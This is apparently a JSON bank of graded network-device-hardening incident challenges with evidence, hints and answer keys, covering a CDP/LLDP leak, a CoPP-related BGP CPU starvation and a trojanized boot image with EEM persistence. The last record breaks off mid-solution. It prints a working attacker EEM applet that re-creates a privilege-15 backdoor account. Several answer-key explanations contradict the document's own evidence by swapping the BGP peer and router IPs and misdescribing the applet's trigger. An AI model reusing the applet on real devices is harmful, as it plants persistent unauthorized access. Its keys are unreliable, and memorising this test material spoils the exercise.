          "disable_lldp_int": "Per-interface `no lldp transmit` and `no lldp receive` eliminates LLDP metadata leaks while preserving VoIP LLDP-MED elsewhere.",
          "acl_guest_to_mgmt": "Filtering traffic from guest VLAN 900 toward `10.90.0.0/24` prevents guests from reaching management planes even if IPs are known.",
          "global_no_cdp_lldp": "Global disablement violates the VoIP architecture requirement and breaks corporate IP phones on `Gi1/0/12`.",
          "move_mgmt_vlan900": "Placing management directly inside the untrusted guest VLAN exposes switch control planes directly at Layer 2."
        },
        "missedGuidance": "Disable both CDP and LLDP on Gi1/0/24 specifically and enforce Guest-to-Management VLAN isolation."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "leaking_interface": "if-gi1-0-24",
        "leaked_mgmt_ip": "ip-10-90-0-12",
        "interface_cdp_fix": "cmd-no-cdp-enable",
        "hardening_controls": [
          "disable_cdp_int",
          "disable_lldp_int",
          "acl_guest_to_mgmt"
        ]
      },
      "incidentSummary": "Lobby access port Gi1/0/24 broadcasted CDP and LLDP frames disclosing switch hostname, IOS-XE 17.3.1 version, native VLAN, and management IP 10.90.0.12 to guest device 192.168.90.55.",
      "rootCause": "Global `cdp run` and `lldp run` enabled discovery beacons on every port by default, and Gi1/0/24 lacked interface-level suppression (`no cdp enable`, `no lldp transmit/receive`). Guest VLAN 900 also had routing reachability to 10.90.0.12.",
      "supportingEvidence": [
        {
          "artifactId": "ev-2",
          "artifactLabel": "Wire Capture on Gi1/0/24",
          "finding": "CDP and LLDP multicast frames contained Management IP 10.90.0.12 and IOS-XE 17.3.1.",
          "supportsConclusion": "Supplied passive reconnaissance data."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "Switch Logs",
          "finding": "192.168.90.55 immediately probed 10.90.0.12:22 after connecting.",
          "supportsConclusion": "Demonstrates direct operational impact."
        }
      ],
      "stepByStepWalkthrough": [
        "Confirm CDP and LLDP metadata broadcast on Gi1/0/24 (ev-2).",
        "Note VoIP requirement on Gi1/0/12 (ev-4) forbidding global `no cdp run`.",
        "Disable CDP & LLDP specifically on Gi1/0/24, block guest-to-management access, and schedule IOS-XE patching."
      ],
      "containmentSteps": [
        "Shut or block 192.168.90.55 reaching 10.90.0.0/24 and apply `no cdp enable` + `no lldp transmit` on Gi1/0/24."
      ],
      "remediationSteps": [
        "Template untrusted access ports with `no cdp enable`, `no lldp transmit`, `no lldp receive`, and explicit Guest->Mgmt ACL deny."
      ],
      "verificationSteps": [
        "Verify `show cdp interface GigabitEthernet1/0/24` reports CDP disabled while `Gi1/0/12` still discovers phones."
      ],
      "keyTakeaways": [
        "Discovery protocols leak valuable fingerprinting intelligence on untrusted ports.",
        "Use per-interface suppression when VoIP/uplinks still require CDP or LLDP."
      ],
      "mitreTechniques": [
        "T1040 - Network Sniffing",
        "T1592 - Gather Victim Host Information"
      ],
      "references": [
        {
          "title": "CIS Cisco IOS Benchmark — Disable CDP/LLDP on Untrusted Interfaces",
          "identifier": "CIS-IOS-CDP"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ndh-07",
    "incidentId": "INC-ACA-NDH-07",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 7,
    "title": "Missing Control-Plane Policing (CoPP) Enabling BGP & SSH CPU Starvation",
    "difficulty": "Hard",
    "severity": "Critical",
    "environment": "ISP Peering Border Router (Cisco IOS-XE)",
    "estimatedMinutes": 20,
    "tags": [
      "copp",
      "control-plane-policing",
      "cpu-dos",
      "bgp-flap"
    ],
    "learningObjectives": [
      "Diagnose control-plane CPU starvation caused by unthrottled punted packets (TTL=1, ICMP floods, unknown TCP SYNs)",
      "Audit `control-plane` QoS policy-maps",
      "Design a safe CoPP policy protecting BGP from trusted peers while rate-limiting untrusted punt traffic"
    ],
    "briefing": "Peering router rtr-pe-02 suffered 99% Route Processor CPU spikes and dropped eBGP sessions with upstream providers at 19:05 UTC. Data-plane interface utilization stayed below 18%, indicating a control-plane punt flood rather than link saturation.",
    "objective": "Analyze the CoPP configuration, CPU process stats, control-plane drop counters, and edge netflow telemetry to identify what traffic overwhelmed the RP and how CoPP must be repaired safely without dropping legitimate eBGP peers.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-pe-02 Control-Plane Policy Config",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-pe-02",
        "content": "ip access-list extended ACL_BGP_PEERS\n 10 permit tcp host 198.51.100.1 any eq bgp\n 20 permit tcp any eq bgp host 198.51.100.1\n!\nclass-map match-any CM_COPP_CRITICAL\n match access-group name ACL_BGP_PEERS\n!\npolicy-map COPP_POLICY\n class CM_COPP_CRITICAL\n  police 2000000\n class class-default\n!\ncontrol-plane\n service-policy input COPP_POLICY"
      },
      {
        "id": "ev-2",
        "label": "show processes cpu sorted (19:06 UTC)",
        "category": "Device Telemetry",
        "formatHint": "table",
        "sourceDevice": "rtr-pe-02",
        "content": "CPU utilization for five seconds: 99%/82%; one minute: 97%; five minutes: 94%\nPID | Runtime(ms) | 5Sec   | Process\n  4 |   842100    | 61.4%  | IP Input (TTL expired / ICMP / TCP punt)\n142 |    98210    | 22.1%  | TCP Listener / SSH & Unknown Syn Punt\n211 |    14200    |  4.5%  | BGP Router"
      },
      {
        "id": "ev-3",
        "label": "show policy-map control-plane Statistics",
        "category": "Device Telemetry",
        "formatHint": "text",
        "sourceDevice": "rtr-pe-02",
        "content": "Service-policy input: COPP_POLICY\n  Class-map: CM_COPP_CRITICAL (match-any) -> 1842 packets conformed; 0 exceeded\n  Class-map: class-default (match-any) -> 4,820,190 packets offered; 0 packets dropped (No policer attached!)"
      },
      {
        "id": "ev-4",
        "label": "NetFlow Control-Plane Punt Capture",
        "category": "Network Flow Log",
        "formatHint": "syslog",
        "sourceDevice": "rtr-pe-02",
        "timezone": "UTC",
        "content": "2026-12-11T19:05:12Z PUNT_FLOW src=198.51.100.210 dst=198.51.100.2 proto=ICMP/TTL=1 rate=42000pps action=punted_to_RP\n2026-12-11T19:05:14Z PUNT_FLOW src=198.51.100.210 dst=198.51.100.2 proto=TCP dport=22/179_spoofed rate=19000pps action=punted_to_RP"
      },
      {
        "id": "ev-5",
        "label": "BGP Hold-Timer Expiry Syslog",
        "category": "Device Logs",
        "formatHint": "syslog",
        "sourceDevice": "rtr-pe-02",
        "timezone": "UTC",
        "content": "2026-12-11T19:07:01Z rtr-pe-02 %BGP-3-NOTIFICATION: sent to neighbor 198.51.100.1 4/0 (hold time expired) 0 bytes"
      }
    ],
    "topology": {
      "summary": "Peering border router rtr-pe-02 peers with upstream ISP BGP router while receiving external internet traffic.",
      "nodes": [
        {
          "id": "atk",
          "label": "External Host (198.51.100.210)",
          "type": "endpoint",
          "ipOrCidr": "198.51.100.210",
          "zone": "External ISP",
          "evidenceIds": [
            "ev-4"
          ]
        },
        {
          "id": "peer",
          "label": "eBGP Peer",
          "type": "router",
          "ipOrCidr": "198.51.100.1",
          "zone": "Upstream ISP",
          "evidenceIds": [
            "ev-1",
            "ev-5"
          ]
        },
        {
          "id": "rtr",
          "label": "rtr-pe-02",
          "type": "router",
          "ipOrCidr": "198.51.100.2",
          "zone": "Peering Edge",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-3",
            "ev-5"
          ]
        }
      ],
      "links": [
        {
          "from": "atk",
          "to": "rtr",
          "label": "External WAN Ingress",
          "protocol": "ICMP/TCP"
        },
        {
          "from": "peer",
          "to": "rtr",
          "label": "eBGP Session",
          "protocol": "TCP/179"
        }
      ]
    },
    "hints": [
      "Inspect `COPP_POLICY` in ev-1 and packet drop stats in ev-3 to find which catch-all class lacks a `police` rate-limiter.",
      "Because `class-default` dropped 0 of 4.8 million punted packets from 198.51.100.210, RP CPU hit 99% (`IP Input`), causing BGP keepalives to miss hold timers (ev-5).",
      "Notice also why BGP peers must remain in `CM_COPP_CRITICAL` (matching `198.51.100.1` on `tcp/179`): if you carelessly drop `class-default` completely without isolating legitimate protocols (OSPF, ARP, SSH, BGP), you can break routing."
    ],
    "investigationFields": [
      {
        "id": "flood_source_ip",
        "label": "External Control-Plane Flood Source IP",
        "prompt": "Identify the external IP sourcing the TTL=1 / TCP punt flood.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "src-198-51-100-210",
            "label": "198.51.100.210"
          },
          {
            "id": "src-198-51-100-1",
            "label": "198.51.100.1"
          },
          {
            "id": "src-198-51-100-2",
            "label": "198.51.100.2"
          },
          {
            "id": "src-192-0-2-80",
            "label": "192.0.2.80"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "starved_routing_port",
        "label": "Disrupted Routing Protocol & Port",
        "prompt": "Which routing protocol and TCP port lost its session due to hold-time expiry?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "port-tcp-179",
            "label": "tcp/179 (BGP)"
          },
          {
            "id": "port-tcp-22",
            "label": "tcp/22 (SSH)"
          },
          {
            "id": "port-udp-520",
            "label": "udp/520 (RIP)"
          },
          {
            "id": "port-tcp-646",
            "label": "tcp/646 (LDP)"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "broken_policy_class",
        "label": "Uncapped CoPP Policy Class",
        "prompt": "Which class inside `COPP_POLICY` lacked any policer and allowed 4.8M packets to hit the RP CPU?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "cls-default",
            "label": "class-default"
          },
          {
            "id": "cls-bgp",
            "label": "CLASS_BGP"
          },
          {
            "id": "cls-mgmt",
            "label": "CLASS_MGMT_SSH"
          },
          {
            "id": "cls-icmp",
            "label": "CLASS_ICMP"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "copp_fix_cmd",
        "label": "CoPP Class-Default Police Command Example",
        "prompt": "Select an IOS-XE CoPP policy-map action under `class-default` to rate-limit excess control-plane punt traffic.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "cmd-police-drop",
            "label": "police 64000 conform-action transmit exceed-action drop"
          },
          {
            "id": "cmd-police-transmit",
            "label": "police 64000 conform-action transmit exceed-action transmit"
          },
          {
            "id": "cmd-no-copp",
            "label": "no service-policy input COPP_POLICY"
          },
          {
            "id": "cmd-priority-percent",
            "label": "priority percent 90"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "safe_deployment_checks",
        "label": "Safe CoPP Hardening Checklist",
        "prompt": "Select all required CoPP best practices so legitimate control protocols stay online.",
        "type": "multi_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "classify_legit_first",
            "label": "Explicitly classify critical routing (BGP peers, IGP), management SSH, and ICMP into prioritized CoPP classes before the default catch-all class"
          },
          {
            "id": "police_class_default",
            "label": "Add strict rate-limiting (`police ... exceed-action drop`) to the default catch-all class and TTL-expired/receive-punt classes"
          },
          {
            "id": "enable_gtsm_ttl",
            "label": "Enable BGP GTSM (`ttl-security hops`) so spoofed off-path BGP packets drop in hardware"
          },
          {
            "id": "remove_copp_policy",
            "label": "Remove `service-policy input COPP_POLICY` from control-plane entirely"
          },
          {
            "id": "drop_all_tcp179",
            "label": "Drop all TCP/179 packets inside CoPP during normal operations"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "flood_source_ip",
        "canonicalAnswer": "src-198-51-100-210",
        "optionExplanations": {
          "src-198-51-100-210": "NetFlow control-plane punt capture identifies external source `198.51.100.210` generating the high-rate TTL=1 punt flood.",
          "src-198-51-100-1": "`198.51.100.1` is the local/peer transit interface, not the flood source.",
          "src-198-51-100-2": "`198.51.100.2` is the legitimate eBGP peer whose session dropped due to CPU starvation.",
          "src-192-0-2-80": "`192.0.2.80` does not appear in `rtr-pe-02` telemetry."
        },
        "missedGuidance": "Check ev-4 `src=` IP."
      },
      {
        "fieldId": "starved_routing_port",
        "canonicalAnswer": "port-tcp-179",
        "optionExplanations": {
          "port-tcp-179": "The syslog confirms BGP (`tcp/179`) hold-timer expiry with neighbor `198.51.100.2` caused by Route Processor CPU starvation.",
          "port-tcp-22": "SSH (`tcp/22`) is a management protocol, not the routing protocol that lost its peering hold timer.",
          "port-udp-520": "RIP (`udp/520`) is not configured or impacted on `rtr-pe-02`.",
          "port-tcp-646": "MPLS LDP (`tcp/646`) is not the routing session recorded in the BGP syslog."
        },
        "missedGuidance": "eBGP uses TCP port 179."
      },
      {
        "fieldId": "broken_policy_class",
        "canonicalAnswer": "cls-default",
        "optionExplanations": {
          "cls-default": "`show policy-map control-plane` shows `class-default` matched 4.8M punt packets with zero policing configured.",
          "cls-bgp": "The BGP class only matches legitimate peering traffic and was starved rather than flooding the CPU.",
          "cls-mgmt": "Management SSH traffic did not account for the 4.8M unpoliced punt packets.",
          "cls-icmp": "The unpoliced catch-all class in `COPP_POLICY` was explicitly `class-default`."
        },
        "missedGuidance": "Check ev-1 and ev-3 for the class missing a policer."
      },
      {
        "fieldId": "copp_fix_cmd",
        "canonicalAnswer": "cmd-police-drop",
        "optionExplanations": {
          "cmd-police-drop": "Configuring `police <bps> conform-action transmit exceed-action drop` caps catch-all punt packets in hardware so the RP CPU remains protected.",
          "cmd-police-transmit": "Setting `exceed-action transmit` allows all excess flood packets through to the CPU without dropping them.",
          "cmd-no-copp": "Removing `COPP_POLICY` strips all control-plane protection from `rtr-pe-02`.",
          "cmd-priority-percent": "Giving `class-default` 90% priority actively prioritizes attack traffic over BGP and SSH."
        },
        "missedGuidance": "Apply a `police <rate>` action with `exceed-action drop` under `class class-default`."
      },
      {
        "fieldId": "safe_deployment_checks",
        "canonicalAnswer": [
          "classify_legit_first",
          "police_class_default",
          "enable_gtsm_ttl"
        ],
        "optionExplanations": {
          "classify_legit_first": "Matching authorized BGP peers and management SSH before `class-default` ensures they are never dropped by the catch-all policer.",
          "police_class_default": "Strictly policing `class-default` and exception punts prevents floods from exhausting RP CPU cycles.",
          "enable_gtsm_ttl": "BGP Generalized TTL Security Mechanism (`ttl-security hops`) discards off-path spoofed BGP packets before CPU processing.",
          "remove_copp_policy": "Removing CoPP leaves the Route Processor completely exposed to control-plane floods.",
          "drop_all_tcp179": "Dropping all TCP/179 tears down legitimate BGP peering sessions."
        },
        "missedGuidance": "Classify critical protocols above class-default, police class-default, and enforce BGP TTL security."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "flood_source_ip": "src-198-51-100-210",
        "starved_routing_port": "port-tcp-179",
        "broken_policy_class": "cls-default",
        "copp_fix_cmd": "cmd-police-drop",
        "safe_deployment_checks": [
          "classify_legit_first",
          "police_class_default",
          "enable_gtsm_ttl"
        ]
      },
      "incidentSummary": "Because `class class-default` inside `COPP_POLICY` lacked a policer, 4.82 million TTL=1 and unsolicited TCP packets from 198.51.100.210 hit the RP CPU uncapped (99%), starving BGP peer 198.51.100.1.",
      "rootCause": "CoPP without a `police` threshold on `class-default` (and uncapped TTL=1 exception punts) leaves the Route Processor exposed to trivial control-plane CPU exhaustion.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "CoPP Config",
          "finding": "class class-default omits a `police` action.",
          "supportsConclusion": "Allows unlimited unmatched traffic onto the RP."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "CoPP Counters",
          "finding": "4,820,190 packets offered to class-default with 0 dropped.",
          "supportsConclusion": "Confirms zero rate-limiting occurred."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect `show processes cpu` (ev-2) showing 61.4% in `IP Input`.",
        "Verify `class-default` dropped 0 packets (ev-3) during the 198.51.100.210 punt flood (ev-4).",
        "Add prioritized CoPP classes for trusted BGP/IGP/SSH, police `class-default` with `exceed-action drop`, and configure BGP GTSM (`ttl-security`)."
      ],
      "containmentSteps": [
        "Apply infrastructure ingress ACL dropping 198.51.100.210 and configure CoPP `class-default` policing conservatively (validate critical classes first!)."
      ],
      "remediationSteps": [
        "Complete CoPP classes (Routing, Management, ICMP, Default-Drop/Police) and test via `conform-action transmit exceed-action transmit` logging before enabling `drop`."
      ],
      "verificationSteps": [
        "Verify `show policy-map control-plane` shows `exceeded` drops in `class-default` while CPU drops below 15% and BGP stays Established."
      ],
      "keyTakeaways": [
        "Every `policy-map` applied to `control-plane` must explicitly rate-limit `class-default` and exception traffic.",
        "Stage CoPP policies in monitor mode before flipping `exceed-action drop` to prevent accidental control outages."
      ],
      "mitreTechniques": [
        "T1498 - Network Denial of Service"
      ],
      "references": [
        {
          "title": "Cisco IOS-XE Control Plane Policing (CoPP) Implementation Guide",
          "identifier": "CISCO-COPP"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "ndh-08",
    "incidentId": "INC-ACA-NDH-08",
    "topicSlug": "network-device-hardening",
    "orderInTopic": 8,
    "title": "Unauthorized Boot Variable & EEM Persistence After Device Compromise",
    "difficulty": "Hard",
    "severity": "Critical",
    "environment": "Enterprise Core Switch (Cisco IOS-XE)",
    "estimatedMinutes": 25,
    "tags": [
      "boot-integrity",
      "eem-persistence",
      "firmware-tampering",
      "incident-recovery"
    ],
    "learningObjectives": [
      "Audit `boot system` variables, flash filesystem binaries, and cryptographic image hashes (`verify /sha512`)",
      "Detect malicious Embedded Event Manager (EEM) applets creating backdoor local users after config cleanup",
      "Clean boot variables, purge unsigned images, and eradicate EEM persistence safely"
    ],
    "briefing": "SOC flagged persistent unauthorized admin user `sysdiag` reappearing on core switch sw-core-02 (10.14.1.5) minutes after every time NetOps deletes it. Even more concerning, the switch is scheduled to reload tonight—and pre-maintenance checks show unfamiliar files in `bootflash:`.",
    "objective": "Analyze the running-config excerpt, boot variable table, `dir bootflash:` listing, image hash check, and syslog to eradicate both the persistence trigger and boot-level compromise.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "sw-core-02 Boot Configuration (`show boot`)",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "sw-core-02",
        "content": "BOOT variable = bootflash:cat9k-custom-diag.bin,12;bootflash:packages.conf,12;\nCONFIG_FILE variable =\nManual Boot = no"
      },
      {
        "id": "ev-2",
        "label": "dir bootflash: & Software Authenticity Check",
        "category": "Device Telemetry",
        "formatHint": "text",
        "sourceDevice": "sw-core-02",
        "content": "Directory of bootflash:/\n 14 -rw- 982104112 Nov 02 2026 packages.conf (Cisco Signed Release 17.9.4a)\n 88 -rw- 984412008 Dec 11 2026 cat9k-custom-diag.bin\n\nsw-core-02# show software authenticity file bootflash:cat9k-custom-diag.bin\n%SIGNATURE_ERROR: Image digital signature verification FAILED (Unsigned / Modified binary)\nKnown good packages.conf SHA-256: verified against Cisco PKI Release Certificate."
      },
      {
        "id": "ev-3",
        "label": "sw-core-02 EEM Applet & Local User Config Excerpt",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "sw-core-02",
        "content": "username sysdiag privilege 15 secret 9 $9$x12BadHash...\n!\nevent manager applet RESTORE_ACCESS\n event syslog pattern \"SYS-5-CONFIG_I\"\n action 1.0 cli command \"enable\"\n action 2.0 cli command \"conf t\"\n action 3.0 cli command \"username sysdiag privilege 15 secret 9 $9$x12BadHash...\"\n action 4.0 cli command \"end\""
      },
      {
        "id": "ev-4",
        "label": "sw-core-02 Syslog Event Trail",
        "category": "Device Logs",
        "formatHint": "syslog",
        "sourceDevice": "sw-core-02",
        "timezone": "UTC",
        "content": "2026-12-11T04:12:00Z sw-core-02 %SYS-5-CONFIG_I: Configured from console by netops on vty0 (10.99.2.15)\n2026-12-11T04:12:01Z sw-core-02 %HA_EM-6-LOG: RESTORE_ACCESS: Executed CLI action re-creating username sysdiag"
      },
      {
        "id": "ev-5",
        "label": "SCP Transfer History on sw-core-02",
        "category": "Network Flow Log",
        "formatHint": "syslog",
        "sourceDevice": "fw-mgmt-01",
        "timezone": "UTC",
        "content": "2026-12-11T02:40:18Z ALLOW TCP 10.14.9.88:55210 -> 10.14.1.5:22 (SCP upload 984 MB)"
      }
    ],
    "topology": {
      "summary": "Core switch sw-core-02 links to operations workstations, jump hosts, and the internal image repository.",
      "nodes": [
        {
          "id": "src",
          "label": "Staging Host 10.14.9.88",
          "type": "endpoint",
          "ipOrCidr": "10.14.9.88",
          "zone": "Internal",
          "evidenceIds": [
            "ev-5"
          ]
        },
        {
          "id": "sw",
          "label": "sw-core-02",
          "type": "switch",
          "ipOrCidr": "10.14.1.5",
          "zone": "Core",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-3",
            "ev-4"
          ]
        },
        {
          "id": "adm",
          "label": "NetOps Jump Host",
          "type": "endpoint",
          "ipOrCidr": "10.99.2.15",
          "zone": "Management",
          "evidenceIds": [
            "ev-4"
          ]
        }
      ],
      "links": [
        {
          "from": "src",
          "to": "sw",
          "label": "SCP Image Upload",
          "protocol": "TCP/22"
        },
        {
          "from": "adm",
          "to": "sw",
          "label": "Admin Config",
          "protocol": "TCP/22"
        }
      ]
    },
    "hints": [
      "Check ev-3 and ev-4: whenever NetOps exits configuration mode (`SYS-5-CONFIG_I`), an Embedded Event Manager applet automatically fires and re-adds `username sysdiag`.",
      "Check ev-1 + ev-2: `BOOT variable` lists `cat9k-custom-diag.bin` first, which failed signature verification (`%SIGNATURE_ERROR`). If the switch reloads tonight, it would boot a trojanized image.",
      "To eradicate completely: delete the EEM applet FIRST (`no event manager applet RESTORE_ACCESS`), THEN delete `username sysdiag`, restore `boot system flash:packages.conf`, and delete `cat9k-custom-diag.bin`."
    ],
    "investigationFields": [
      {
        "id": "rogue_image_file",
        "label": "Unsigned Boot Image Filename",
        "prompt": "Select the exact filename of the unsigned binary injected into the boot variable.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "img-custom-diag",
            "label": "cat9k-custom-diag.bin"
          },
          {
            "id": "img-packages-conf",
            "label": "packages.conf"
          },
          {
            "id": "img-iosxe-signed",
            "label": "cat9k_iosxe.17.09.04a.SPA.bin"
          },
          {
            "id": "img-vlan-dat",
            "label": "vlan.dat"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "eem_applet_name",
        "label": "Persistent EEM Applet Name",
        "prompt": "Identify the Embedded Event Manager applet restoring `sysdiag`.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "eem-restore-access",
            "label": "RESTORE_ACCESS"
          },
          {
            "id": "eem-auto-save",
            "label": "AUTO_SAVE_CFG"
          },
          {
            "id": "eem-sysdiag-watch",
            "label": "SYSDIAG_MON"
          },
          {
            "id": "eem-boot-check",
            "label": "BOOT_VERIFY"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "scp_source_ip",
        "label": "Host Uploading Unauthorized Image",
        "prompt": "Which internal IP uploaded the 984 MB file over SSH/SCP at 02:40 UTC?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "ip-10-14-9-88",
            "label": "10.14.9.88"
          },
          {
            "id": "ip-10-99-2-15",
            "label": "10.99.2.15"
          },
          {
            "id": "ip-10-14-1-5",
            "label": "10.14.1.5"
          },
          {
            "id": "ip-10-14-9-1",
            "label": "10.14.9.1"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "boot_fix_cmd",
        "label": "Command to Restore Legitimate Signed Boot Path",
        "prompt": "Select the IOS-XE global command to restore booting strictly from `packages.conf`.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "cmd-boot-packages",
            "label": "boot system flash:packages.conf"
          },
          {
            "id": "cmd-boot-diag",
            "label": "boot system flash:cat9k-custom-diag.bin"
          },
          {
            "id": "cmd-reload-now",
            "label": "reload in 0"
          },
          {
            "id": "cmd-no-boot-manual",
            "label": "boot manual"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "eradication_sequence",
        "label": "Complete Eradication & Recovery Plan",
        "prompt": "Select all required eradication steps before allowing sw-core-02 to reload.",
        "type": "multi_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "remove_eem_then_user",
            "label": "Remove the persistence EEM applet first, then delete username sysdiag"
          },
          {
            "id": "reset_boot_delete_bin",
            "label": "Clear the boot variable back to signed `packages.conf` and delete the unsigned binary from `bootflash:`"
          },
          {
            "id": "verify_rommon_and_reload",
            "label": "Verify Cisco signed software authenticity and hardware trust anchor / ROMMON before reload"
          },
          {
            "id": "reload_immediately_first",
            "label": "Reload immediately without changing the BOOT variable"
          },
          {
            "id": "delete_user_only",
            "label": "Delete username sysdiag without touching the EEM applet"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "rogue_image_file",
        "canonicalAnswer": "img-custom-diag",
        "optionExplanations": {
          "img-custom-diag": "`show boot` and `dir bootflash:` show `cat9k-custom-diag.bin` failed software authenticity verification and was prepended to the boot path.",
          "img-packages-conf": "`packages.conf` is the legitimate Cisco-signed install-mode boot target.",
          "img-iosxe-signed": "The official SPA release image is legitimately signed and not the rogue binary.",
          "img-vlan-dat": "`vlan.dat` stores VLAN database records, not a bootable firmware image."
        },
        "missedGuidance": "Check the failed signature filename in ev-1 and ev-2."
      },
      {
        "fieldId": "eem_applet_name",
        "canonicalAnswer": "eem-restore-access",
        "optionExplanations": {
          "eem-restore-access": "The EEM configuration excerpt shows `event manager applet RESTORE_ACCESS` watching for deletion of `sysdiag` and recreating it automatically.",
          "eem-auto-save": "`AUTO_SAVE_CFG` does not appear as the persistence applet in `sw-core-02`.",
          "eem-sysdiag-watch": "`SYSDIAG_MON` is not the configured applet name; the applet is named `RESTORE_ACCESS`.",
          "eem-boot-check": "`BOOT_VERIFY` does not exist in the EEM config excerpt."
        },
        "missedGuidance": "Read the `event manager applet` name in ev-3 and ev-4."
      },
      {
        "fieldId": "scp_source_ip",
        "canonicalAnswer": "ip-10-14-9-88",
        "optionExplanations": {
          "ip-10-14-9-88": "The SCP transfer history records `10.14.9.88` uploading the 984 MB unsigned binary at 02:40 UTC.",
          "ip-10-99-2-15": "`10.99.2.15` is the legitimate admin bastion IP, not the rogue SCP uploader.",
          "ip-10-14-1-5": "`10.14.1.5` is not the source IP of the 02:40 UTC SCP upload.",
          "ip-10-14-9-1": "`10.14.9.1` does not appear in the SCP transfer history."
        },
        "missedGuidance": "Read the SCP source IP in ev-5."
      },
      {
        "fieldId": "boot_fix_cmd",
        "canonicalAnswer": "cmd-boot-packages",
        "optionExplanations": {
          "cmd-boot-packages": "`boot system flash:packages.conf` (after clearing the rogue entry) ensures `sw-core-02` boots the legitimate signed install packages.",
          "cmd-boot-diag": "Pointing `boot system` at `cat9k-custom-diag.bin` executes the unsigned rogue firmware.",
          "cmd-reload-now": "Reloading before fixing the boot variable would boot the switch straight into the trojanized image.",
          "cmd-no-boot-manual": "`boot manual` drops the switch to ROMMON on reboot instead of restoring signed automatic boot."
        },
        "missedGuidance": "Point `boot system` strictly to `bootflash:packages.conf` (or `flash:packages.conf`)."
      },
      {
        "fieldId": "eradication_sequence",
        "canonicalAnswer": [
          "remove_eem_then_user",
          "reset_boot_delete_bin",
          "verify_rommon_and_reload"
        ],
        "optionExplanations": {
          "remove_eem_then_user": "Removing `RESTORE_ACCESS` before deleting `sysdiag` stops the applet from immediately recreating the backdoor account.",
          "reset_boot_delete_bin": "Resetting `boot system` and deleting `cat9k-custom-diag.bin` removes the staged firmware persistence.",
          "verify_rommon_and_reload": "Verifying Cisco signed image authenticity and hardware trust anchor confirms integrity prior to reboot.",
          "reload_immediately_first": "Reloading before clearing `BOOT` activates the unsigned trojanized firmware.",
          "delete_user_only": "Deleting `sysdiag` while `RESTORE_ACCESS` remains active triggers the EEM applet to resurrect the account immediately."
        },
        "missedGuidance": "Never reload while an unsigned image sits first in the BOOT variable; remove EEM first, then user, then restore boot."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "rogue_image_file": "img-custom-diag",
        "eem_applet_name": "eem-restore-access",
        "scp_source_ip": "ip-10-14-9-88",
        "boot_fix_cmd": "cmd-boot-packages",
        "eradication_sequence": [
          "remove_eem_then_user",
          "reset_boot_delete_bin",
          "verify_rommon_and_reload"
        ]
      },
      "incidentSummary": "An intruder uploaded unsigned `cat9k-custom-diag.bin` from 10.14.9.88 and prepended it to the `BOOT` variable, while EEM applet `RESTORE_ACCESS` automatically recreated `username sysdiag` upon every `SYS-5-CONFIG_I` syslog event.",
      "rootCause": "Lack of SCP/management ACLs, unmonitored `boot system` changes, and EEM CLI automation allowed persistent user resurrection and staged a trojanized firmware boot.",
      "supportingEvidence": [
        {
          "artifactId": "ev-2",
          "artifactLabel": "Software Authenticity Check",
          "finding": "cat9k-custom-diag.bin FAILED signature verification.",
          "supportsConclusion": "Confirms unsigned/tampered OS binary."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "EEM Config",
          "finding": "RESTORE_ACCESS hooks SYS-5-CONFIG_I to recreate `sysdiag`.",
          "supportsConclusion": "Explains why deleting `sysdiag` alone kept failing."
        }
      ],
      "stepByStepWalkthrough": [
        "Inspect ev-3 & ev-4 to see EEM `RESTORE_ACCESS` firing every time NetOps exits config mode.",
        "Inspect ev-1 & ev-2 to spot `cat9k-custom-diag.bin` failing signature verification ahead of `packages.conf`.",
        "Remove EEM applet -> remove `sysdiag` -> reset `boot system` -> delete unsigned binary -> isolate 10.14.9.88."
      ],
      "containmentSteps": [
        "Cancel any scheduled reload until `BOOT` points solely to verified `packages.conf` and `cat9k-custom-diag.bin` is removed.",
        "Isolate 10.14.9.88 and revoke compromised credentials."
      ],
      "remediationSteps": [
        "Enforce `no ip scp server enable` unless explicitly needed, protect VTY/SCP with management ACLs, and alert SIEM on `%HA_EM` and `boot system` changes."
      ],
      "verificationSteps": [
        "Run `show boot`, `show software authenticity running`, and `show event manager policy registered` to verify clean state."
      ],
      "keyTakeaways": [
        "EEM applets can silently maintain persistence against manual account deletion unless audited.",
